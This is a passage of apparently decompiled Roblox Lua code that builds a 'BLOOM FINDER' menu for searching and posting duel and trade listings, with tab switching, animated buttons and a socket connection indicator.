		local v1902 = createTextButton(t1.isInterfacePaused and "Listings: PAUSED" or "Listings: LIVE", 11, t1.isInterfacePaused and Color3.fromRGB(0, 105, 155) or Color3.fromRGB(40, 120, 70))

		v1902.MouseButton1Click:Connect(function()
			t1.isInterfacePaused = not t1.isInterfacePaused

			if t1.isInterfacePaused then
				v1902.Text = "Listings: PAUSED"
				v1902.BackgroundColor3 = Color3.fromRGB(0, 105, 155)
			else
				v1902.Text = "Listings: LIVE"
				v1902.BackgroundColor3 = Color3.fromRGB(40, 120, 70)
				pcall(function()
					if updatePlayersListIncremental then
						updatePlayersListIncremental()
					end

					if updateTradePlayersListIncremental then
						updateTradePlayersListIncremental()
					end
				end)
			end
		end)
		createTextButton("Close Settings", 12, Color3.fromRGB(0, 125, 175)).MouseButton1Click:Connect(function()
			fua8.settingsOpen = false
			v1871("duels")
		end)

		return Frame
	end

	applySearchFilter = function()
		if not fua8.main then
			return
		end

		local v1903 = string.lower(tostring(fua8.search or ""))

		local function v1904(p361)
			if not p361 then
				return
			end

			for _, child in ipairs(p361:GetChildren()) do
				if child:IsA("Frame") and child:GetAttribute("ItemId") then
					if v1903 == "" then
						child.Visible = true
					else
						local v1907 = string.lower(child.Name)

						for _, descendant in ipairs(child:GetDescendants()) do
							if descendant:IsA("TextLabel") or descendant:IsA("TextButton") then
								v1907 ..= " " .. string.lower(descendant.Text or "")
							end
						end

						child.Visible = string.find(v1907, v1903, 1, true) ~= nil
					end
				end
			end
		end

		v1904(fua8.main:FindFirstChild("PlayersScrollingFrame", true))
		v1904(fua8.main:FindFirstChild("TradePlayersScrollingFrame", true))
	end

	local function v1910()
		if fua8.main then
			pcall(function()
				fua8.main:Destroy()
			end)
		end

		fua8.main = nil
		fua8.scaleObj = nil
		t1.parent11 = nil
		t1.parent12 = nil
		t1.isPvpFinderOpen = false
		t1.isTradeFinderOpen = false
		fua8.mainVisible = false
	end

	v1871 = function(p362)
		local t85 = {
			duels = "Duels",
			trades = "Trade",
			settings = "Settings",
			misc = "Misc"
		}

		if not t85[p362] then
			p362 = "duels"
		end

		fua8.tab = p362
		fua8.settingsOpen = p362 == "settings"

		if not fua8.main or not fua8.pepsi then
			return
		end

		local pepsi = fua8.pepsi
		local shownTab = pepsi.shownTab
		local v1914 = t85[p362]

		pepsi.shownTab = v1914

		for k, finderPage in pairs(pepsi.finderPages) do
			finderPage.Visible = k == p362
		end

		local v1917 = pepsi.tabIndex[v1914]

		if pepsi.finderPillTween then
			pepsi.finderPillTween:Cancel()
		end

		pepsi.finderPillTween = pepsi.tween(pepsi.indicator, 0.45, {
			Position = UDim2.new((v1917 - 1) / 4, 0, 0, 0)
		}, Enum.EasingStyle.Quint)

		if pepsi.pillGlow then
			pepsi.tween(pepsi.pillGlow, 0.45, {
				Position = UDim2.new((v1917 - 1) / 4 + 0.125, 0, 0.5, 0)
			}, Enum.EasingStyle.Quint)
		end

		for k, navPart in pairs(pepsi.navParts) do
			local Text = k == v1914 and pepsi.Theme.Text or pepsi.Theme.SubText

			pepsi.tween(navPart.icon, 0.2, {
				TextColor3 = Text
			})
			pepsi.tween(navPart.label, 0.2, {
				TextColor3 = Text
			})
		end

		pepsi.brandLine.Text = string.upper(v1914)

		if shownTab ~= v1914 then
			local v1921 = pepsi.finderPages[p362]

			v1921.Position = UDim2.fromOffset(18, 0)
			pepsi.finderPageTweens = pepsi.finderPageTweens or {}

			if pepsi.finderPageTweens[v1921] then
				pepsi.finderPageTweens[v1921]:Cancel()
			end

			pepsi.finderPageTweens[v1921] = pepsi.tween(v1921, 0.3, {
				Position = UDim2.fromOffset(0, 0)
			})
		end

		if p362 == "duels" then
			pcall(updatePlayersListIncremental)
		elseif p362 == "trades" then
			pcall(updateTradePlayersListIncremental)
		end

		pcall(applySearchFilter)
	end

	local setBloomMenuVisible
	local function v1922(p363)
		v1910()

		if not t1.zlChat then
			return
		end

		local PepsiStartupError = t1.zlChat:FindFirstChild("PepsiStartupError")

		if PepsiStartupError then
			PepsiStartupError:Destroy()
		end

		local v1924 = v1542(t1.zlChat)

		fua8.pepsi = v1924

		local outer = v1924.outer

		fua8.main = outer
		fua8.scaleObj = outer:FindFirstChild("UserScale")
		v1924.finderPages = {}

		local function v1926(p364)
			if not p364:IsA("GuiObject") or p364.BackgroundTransparency >= 1 then
				return
			end

			if p364:IsA("TextButton") then
				if not p364:FindFirstChildOfClass("UIGradient") then
					local UIGradient = Instance.new("UIGradient")

					UIGradient.Name = "ZLGoldFinish"
					UIGradient.Rotation = 90
					UIGradient.Color = ColorSequence.new(Color3.fromRGB(0, 225, 255), Color3.fromRGB(20, 70, 150))
					UIGradient.Parent = p364
				end
			elseif p364:IsA("Frame") and p364:GetAttribute("ItemId") then
				p364.BackgroundColor3 = v1924.Theme.Panel

				if not p364:FindFirstChild("ZLGoldFinish") then
					local UIGradient = Instance.new("UIGradient")

					UIGradient.Name = "ZLGoldFinish"
					UIGradient.Rotation = 110
					UIGradient.Color = ColorSequence.new(Color3.fromRGB(210, 245, 255), Color3.fromRGB(55, 95, 125))
					UIGradient.Parent = p364
				end
			end
		end

		outer.DescendantAdded:Connect(function(descendant)
			task.defer(function()
				if descendant.Parent then
					v1926(descendant)
				end
			end)
		end)

		local function v1929(p365)
			local Frame = v1924.new("Frame", {
				Name = "FinderPage_" .. p365,
				Size = UDim2.fromScale(1, 1),
				BackgroundTransparency = 1,
				Visible = false,
				Parent = v1924.content
			})

			v1924.finderPages[p365] = Frame

			return Frame
		end

		for _, v in ipairs({
			{
				"duels",
				"PlayersScrollingFrame",
				"DuelsCount"
			},
			{
				"trades",
				"TradePlayersScrollingFrame",
				"TradesCount"
			}
		}) do
			local v1933 = v1929(v[1])
			local v1934 = v1924.text({
				Class = "TextButton",
				Name = "PostButton",
				Text = v[1] == "duels" and "+ POST YOUR BRAINROT TO DUELS" or "+ POST YOUR BRAINROT TO TRADE",
				TextXAlignment = Enum.TextXAlignment.Center,
				FontFace = v1924.Fonts.Bold,
				TextSize = 11,
				BackgroundColor3 = v1924.Theme.Accent,
				BackgroundTransparency = 0,
				Size = UDim2.new(1, -28, 0, 32),
				Position = UDim2.fromOffset(14, 6),
				Parent = v1933
			}, { v1924.corner(10) })

			v1934.Activated:Connect(function()
				v1924.ripple(v1934)
				t1.showPlotInventoryWindow(v[1] == "trades")
			end)
			v1924.new("ScrollingFrame", {
				Name = v[2],
				Size = UDim2.new(1, -28, 1, -50),
				Position = UDim2.fromOffset(14, 46),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ScrollBarThickness = 3,
				ScrollBarImageColor3 = v1924.Theme.Accent,
				CanvasSize = UDim2.new(),
				AutomaticCanvasSize = Enum.AutomaticSize.Y,
				Parent = v1933
			}, {
				v1924.list(12),
				v1924.padding(4, 12, 2, 6)
			})
			v1924.text({
				Name = v[3],
				Text = "0",
				Visible = false,
				Parent = v1933
			})
		end

		local v1935 = v1929("settings")
		local v1936 = createFrame(v1935)

		v1936.Position = UDim2.fromOffset(14, 6)
		v1936.Size = UDim2.new(1, -28, 1, -12)
		v1936.Visible = true

		local v1937 = v1929("misc")
		local v1938 = v1872(v1937)

		v1938.Position = UDim2.fromOffset(14, 6)
		v1938.Size = UDim2.new(1, -28, 1, -12)
		v1938.Visible = true
		v1924.applySearch = function(p366)
			fua8.search = p366
			applySearchFilter()
		end

		local t86 = {
			Duels = "duels",
			Trade = "trades",
			Settings = "settings",
			Misc = "misc"
		}

		for k, tab in pairs(v1924.tabs) do
			tab.Activated:Connect(function()
				v1924.playClick(1)
				v1871(t86[k])
			end)
		end

		v1924.minimize.Activated:Connect(function()
			outer.Visible = false
			fua8.mainVisible = false

			if setBloomMenuVisible then setBloomMenuVisible(true) end
		end)

		local function v1942(p367)
			if p367:IsA("TextLabel") or p367:IsA("TextButton") or p367:IsA("TextBox") then
				if p367.Font == Enum.Font.GothamBlack then
					p367.FontFace = v1924.Fonts.Title
				elseif p367.Font == Enum.Font.GothamBold then
					p367.FontFace = v1924.Fonts.Bold
				elseif p367.Font == Enum.Font.Gotham then
					p367.FontFace = v1924.Fonts.Medium
				end
			end

			if p367:IsA("Frame") and p367:GetAttribute("ItemId") then
				p367.BackgroundColor3 = v1924.Theme.Panel

				local UIStroke = p367:FindFirstChildOfClass("UIStroke")

				if UIStroke then
					UIStroke.Color = v1924.Theme.Stroke
				end
			end
		end

		for _, descendant in ipairs(outer:GetDescendants()) do
			v1942(descendant)
			v1926(descendant)
		end

		outer.DescendantAdded:Connect(function(descendant)
			task.defer(function()
				if descendant.Parent then
					v1942(descendant)
				end
			end)
		end)
		t1.parent11 = outer
		t1.parent12 = outer
		t1.isPvpFinderOpen = true
		t1.isTradeFinderOpen = true
		fua8.mainVisible = true
		v1871(p363 or "duels")
		v1437()

		local connection = workspace.CurrentCamera and workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(v1437)

		outer.Destroying:Connect(function()
			if connection then
				connection:Disconnect()
			end
		end)
	end
	local function v1947(p368)
		if fua8.main and fua8.main.Parent then
			fua8.main.Visible = true
			fua8.main.AnchorPoint = Vector2.new(0.5, 0.5)
			fua8.main.Position = UDim2.new(0.5, 0, 0.52, 0)
			fua8.mainVisible = true

			if setBloomMenuVisible then setBloomMenuVisible(false) end

			v1871(p368 or fua8.tab or "duels")
		else
			local function v1948()
				v1922(p368 or "duels")
			end

			local ok, result = xpcall(v1948, debug.traceback)

			if not ok then
				warn("[BLOOM FINDER] " .. tostring(result))

				local FUA8Main = t1.zlChat:FindFirstChild("FUA8Main")

				if FUA8Main then
					FUA8Main:Destroy()
				end

				fua8.main = nil
				fua8.pepsi = nil
				fua8.mainVisible = false

				local Frame = Instance.new("Frame")

				Frame.Name = "PepsiStartupError"
				Frame.Size = UDim2.fromOffset(360, 220)
				Frame.Position = UDim2.fromScale(0.5, 0.5)
				Frame.AnchorPoint = Vector2.new(0.5, 0.5)
				Frame.BackgroundColor3 = Color3.fromRGB(13, 13, 14)
				Frame.ZIndex = 6000
				Frame.Parent = t1.zlChat

				local TextBox = Instance.new("TextBox")

				TextBox.Size = UDim2.new(1, -24, 1, -24)
				TextBox.Position = UDim2.fromOffset(12, 12)
				TextBox.BackgroundTransparency = 1
				TextBox.TextColor3 = Color3.fromRGB(247, 239, 220)
				TextBox.TextSize = 12
				TextBox.Font = Enum.Font.Code
				TextBox.TextWrapped = true
				TextBox.TextYAlignment = Enum.TextYAlignment.Top
				TextBox.ClearTextOnFocus = false
				TextBox.Text = "BLOOM FINDER could not open. Copy this error:\n" .. tostring(result)
				TextBox.ZIndex = 6001
				TextBox.Parent = Frame
			end

			if setBloomMenuVisible then setBloomMenuVisible(false) end
		end
	end
	local function v1954()
		if fua8.main then
			fua8.main.Visible = false
		end

		fua8.mainVisible = false

		if setBloomMenuVisible then setBloomMenuVisible(true) end
	end
	local function v1955()
		if fua8.eBtn and fua8.eBtn.Parent then
			return
		end

		if not t1.zlChat then
			return
		end

		local TextButton = Instance.new("TextButton")

		TextButton.Name = "FascesPVP"
		TextButton.AnchorPoint = Vector2.new(0, 0)
		TextButton.Size = UDim2.fromOffset(104, 28)
		TextButton.Position = UDim2.new(0, 8, 0, 64)
		TextButton.BackgroundColor3 = Color3.fromRGB(8, 18, 30)
		TextButton.BorderSizePixel = 0
		TextButton.Text = "BLOOM FINDER"
		TextButton.TextColor3 = Color3.fromRGB(235, 250, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextSize = 11
		TextButton.AutoButtonColor = false
		TextButton.ZIndex = 5000
		TextButton.Parent = t1.zlChat
		createUICorner(TextButton, 9)
		local menuStroke = createUIStroke(TextButton, 1.4, 0.2)
		local menuShadow = Instance.new("ImageLabel")
		menuShadow.Name = "BloomMenuShadow"
		menuShadow.BackgroundTransparency = 1
		menuShadow.Image = "rbxassetid://1316045217"
		menuShadow.ImageColor3 = Color3.fromRGB(0, 0, 0)
		menuShadow.ImageTransparency = 0.48
		menuShadow.ScaleType = Enum.ScaleType.Slice
		menuShadow.SliceCenter = Rect.new(10, 10, 118, 118)
		menuShadow.Size = UDim2.new(1, 18, 1, 18)
		menuShadow.Position = UDim2.fromOffset(-9, -8)
		menuShadow.ZIndex = 4999
		menuShadow.Parent = TextButton

		local UIGradient = Instance.new("UIGradient")

		UIGradient.Rotation = 90
		UIGradient.Color = ColorSequence.new(Color3.fromRGB(0, 220, 255), Color3.fromRGB(20, 70, 150))
		UIGradient.Parent = TextButton

		local status = Instance.new("TextLabel")
		status.Name = "BloomConnectionStatus"
		status.Size = UDim2.fromOffset(34, 28)
		status.Position = UDim2.new(0, 116, 0, 64)
		status.BackgroundColor3 = Color3.fromRGB(7, 13, 22)
		status.BackgroundTransparency = 0.08
		status.BorderSizePixel = 0
		status.Font = Enum.Font.GothamBlack
		status.TextSize = 17
		status.Text = "×"
		status.TextColor3 = Color3.fromRGB(0, 190, 255)
		status.ZIndex = 5001
		status.Parent = t1.zlChat
		createUICorner(status, 9)
		local statusStroke = createUIStroke(status, 1.2, 0.18)

		local function refreshConnectionStatus()
			local connected = t1.isSocketConnected == true and t1.isSocketAuthenticated == true
			status.Text = connected and "➜" or "×"
			status.TextColor3 = connected and Color3.fromRGB(0, 235, 255) or Color3.fromRGB(0, 145, 220)
			statusStroke.Color = connected and Color3.fromRGB(0, 220, 255) or Color3.fromRGB(0, 125, 200)
		end
		refreshConnectionStatus()
		local statusAlive = true
		local statusThread = task.spawn(function()
			while statusAlive and status.Parent do
				refreshConnectionStatus()
				task.wait(1)
			end
		end)

		local tween

		local function v1959(p369)
			if tween then
				tween:Cancel()
			end

			tween = TweenService:Create(TextButton, TweenInfo.new(0.18, Enum.EasingStyle.Quad), {
				BackgroundColor3 = p369
			})
			tween:Play()
		end

		TextButton.MouseEnter:Connect(function()
			v1959(Color3.fromRGB(0, 65, 100))
		end)
		TextButton.MouseLeave:Connect(function()
			v1959(Color3.fromRGB(8, 18, 30))
		end)
		TextButton.Activated:Connect(function()
			if fua8.main and fua8.main.Parent and fua8.main.Visible then
				v1954()
			else
				v1947(fua8.tab or "duels")
			end
		end)
		fua8.eBtn = TextButton
		TextButton.Visible = true
		setBloomMenuVisible = function(shouldShow)
			if shouldShow then
				TextButton.Visible = true
				status.Visible = true
				TextButton.TextTransparency = 1
				TextButton.BackgroundTransparency = 1
				status.TextTransparency = 1
				TextButton.Position = UDim2.new(0, 0, 0, 64)
				TweenService:Create(TextButton, TweenInfo.new(0.24, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Position = UDim2.new(0, 8, 0, 64), TextTransparency = 0, BackgroundTransparency = 0.08}):Play()
				TweenService:Create(status, TweenInfo.new(0.2), {TextTransparency = 0, BackgroundTransparency = 0.08}):Play()
			else
				local a = TweenService:Create(TextButton, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {Position = UDim2.new(0, -18, 0, 64), TextTransparency = 1, BackgroundTransparency = 1})
				TweenService:Create(status, TweenInfo.new(0.15), {TextTransparency = 1, BackgroundTransparency = 1}):Play()
				a:Play()
				a.Completed:Connect(function()
					if fua8.mainVisible then TextButton.Visible = false; status.Visible = false end
				end)
			end
		end
	end

	openPvPFinder = function()
		if fua8.main then
			if fua8.main.Parent and fua8.main.Visible and fua8.tab == "duels" then
				v1954()

				return
			end
		end

		v1947("duels")
	end
	openTradeFinder = function()
		if fua8.main and fua8.main.Parent then
			if fua8.main.Visible and fua8.tab == "trades" then
				v1954()

				return
			end
		end

		v1947("trades")
	end

	local updatePlayersListIncremental_ = updatePlayersListIncremental

	updatePlayersListIncremental = function()
		if type(updatePlayersListIncremental_) == "function" then
			updatePlayersListIncremental_()
		end

		pcall(applySearchFilter)
		pcall(function()
			if fua8.main then
				local DuelsCount = fua8.main:FindFirstChild("DuelsCount", true)

				if DuelsCount then
					DuelsCount.Text = tostring(#(t1.pvpListings or {}))
				end
			end
		end)
	end

	local updateTradePlayersListIncremental_ = updateTradePlayersListIncremental

	updateTradePlayersListIncremental = function()
		if type(updateTradePlayersListIncremental_) == "function" then
			updateTradePlayersListIncremental_()
		end

		pcall(applySearchFilter)
		pcall(function()
			if fua8.main then
				local TradesCount = fua8.main:FindFirstChild("TradesCount", true)

				if TradesCount then
					TradesCount.Text = tostring(#(t1.tradeListings or {}))
				end
			end
		end)
	end
	task.defer(function()
		task.wait(0.4)
		v1955()
		v1910()
		fua8.mainVisible = false

		if fua8.eBtn then
			fua8.eBtn.Visible = true
		end
	end)
end

task.spawn(function()
	while t1.zlChat and t1.zlChat.Parent do
		task.wait(15)

		if t1.webSocketBlocked and not t1.hasFascesAccess() then
			t1.setWebSocketBlocked(false)
		end
	end
end)